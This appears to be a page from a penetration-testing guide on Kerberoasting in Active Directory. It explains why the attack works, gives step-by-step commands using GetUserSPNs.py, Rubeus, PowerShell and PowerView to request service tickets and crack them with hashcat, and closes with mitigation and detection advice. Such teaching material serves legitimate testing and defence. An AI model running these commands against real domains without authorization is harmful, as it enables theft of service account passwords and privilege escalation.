[Home](../README.md) / [Active Directory](README.md) / Active Directory: Kerberos

# Kerberoasting

| Reference | Details |
|---|---|
| **Summary** | Any domain user can request a ticket encrypted with a service account's password. |
| **Impact** | Offline recovery of service account passwords, which often have high rights. |
| **Typical severity** | High |
| **CWE** | [CWE-521](https://cwe.mitre.org/data/definitions/521.html), [CWE-916](https://cwe.mitre.org/data/definitions/916.html) |
| **Tools** | GetUserSPNs.py, Rubeus, Hashcat |
| **Remediation** | Use group managed service accounts and AES encryption. |
| **Practice** | 3 step-by-step tests |

**On this page:** [What it is](#what-it-is) · [Why it works](#why-it-works) · [Commands explained](#commands-explained) · [Tests](#tests) · [Reading the results](#reading-the-results) · [Mitigation](#mitigation)

## What it is

A service ticket is encrypted with a key made from the password of the service account. Any domain user can request it and test passwords offline. Accounts with weak passwords and an SPN are at risk.

| Ticket starts with | Encryption | Hashcat mode |
|---|---|---|
| `$krb5tgs$23$` | RC4 | 13100 |
| `$krb5tgs$17$` | AES-128 | 19600 |
| `$krb5tgs$18$` | AES-256 | 19700 |

## Why it works

1. A user logs in and asks for a ticket for any SPN.
2. The KDC gives the ticket without checking whether the user needs the service.
3. Part of the ticket is encrypted with the password key of the service account.
4. The user guesses passwords offline and checks which one opens the ticket.

There are no failed logins and no lockouts. The ticket itself gives no access. Only a password that is guessed successfully does. Computer accounts also have SPNs, but their long random passwords cannot be guessed.

## Commands explained

| Option | Meaning |
|---|---|
| `GetUserSPNs.py` without option | List accounts with an SPN |
| `-request` | Request tickets for all of them |
| `-request-user NAME` | Request one ticket |
| `-outputfile FILE` | Save in Hashcat format |
| `Rubeus /stats` | Count accounts by encryption and password age |
| `Rubeus /ldapfilter:'admincount=1'` | Only accounts with present or past high rights |
| `Rubeus /nowrap` | Print the ticket on one line |
| `Rubeus /outfile:FILE` | Save the result |

## Tests

Select a test to open its steps.

<details>
<summary><b>Test 1: Request tickets from Linux</b></summary>

**Goal:** Check the password strength of service accounts.

**Method:** List accounts with an SPN, request one ticket and test it offline.

**Steps**

1. List the accounts. The tool asks for the password:

```bash
GetUserSPNs.py -dc-ip DC_IP example.local/USER
```

2. Choose accounts by their group membership, then request a ticket:

```bash
GetUserSPNs.py -dc-ip DC_IP example.local/USER -request-user SERVICE_USER -outputfile ticket.txt
```

3. Test it offline:

```bash
hashcat -m 13100 ticket.txt wordlist.txt
```

</details>

<details>
<summary><b>Test 2: Request tickets from Windows</b></summary>

**Goal:** Run the same test from a domain host.

**Method:** Use Rubeus, and check the encryption type first.

**Steps**

1. Show statistics without requesting tickets:

```cmd
Rubeus.exe kerberoast /stats
```

2. Request a ticket for one user:

```cmd
Rubeus.exe kerberoast /user:SERVICE_USER /nowrap
```

3. Without tools, list SPNs with a Windows command:

```cmd
setspn.exe -Q */*
```

4. Report every privileged account with an SPN, even if its password is not found.

</details>

<details>
<summary><b>Test 3: Request a ticket without extra tools</b></summary>

**Goal:** Understand the process with commands from Windows.

**Method:** Use the .NET class for Kerberos, then look at the ticket.

**Steps**

1. List the SPNs of user accounts:

```cmd
setspn.exe -T example.local -Q */*
```

2. Request one ticket:

```powershell
Add-Type -AssemblyName System.IdentityModel
New-Object System.IdentityModel.Tokens.KerberosRequestorSecurityToken -ArgumentList "MSSQLSvc/HOST01.example.local:1433"
```

3. Look at the ticket and its encryption type:

```cmd
klist
```

4. PowerView does the request and the conversion in one step:

```powershell
Get-DomainUser -Identity SERVICE_USER | Get-DomainSPNTicket -Format Hashcat
```

</details>

## Reading the results

| `msDS-SupportedEncryptionTypes` | Meaning |
|---|---|
| 0 or empty | Default setting |
| 4 | RC4 only |
| 24 | AES-128 and AES-256 |

- RC4 (type 23) is much faster to test than AES (types 17 and 18).
- Older domain controllers may return RC4 on request even for an account with AES. Servers from 2019 return the strongest type that the account supports.
- `KRB_AP_ERR_SKEW` means that your clock is wrong.
- If a ticket was copied with line breaks, remove them with `tr -d ' \n'`.
- After success, check the groups and hosts of the account. A SQL service account is often a database administrator.

## Mitigation

- Use group managed service accounts, or passwords longer than 25 characters.
- Turn off RC4 after a compatibility check.
- Remove service accounts from privileged groups.
- Alert on many 4769 events from one user, especially with encryption type `0x17`.

---

Previous: [How Kerberos works](12-kerberos-explained.md) | Next: [AS-REP roasting](14-as-rep-roasting.md)
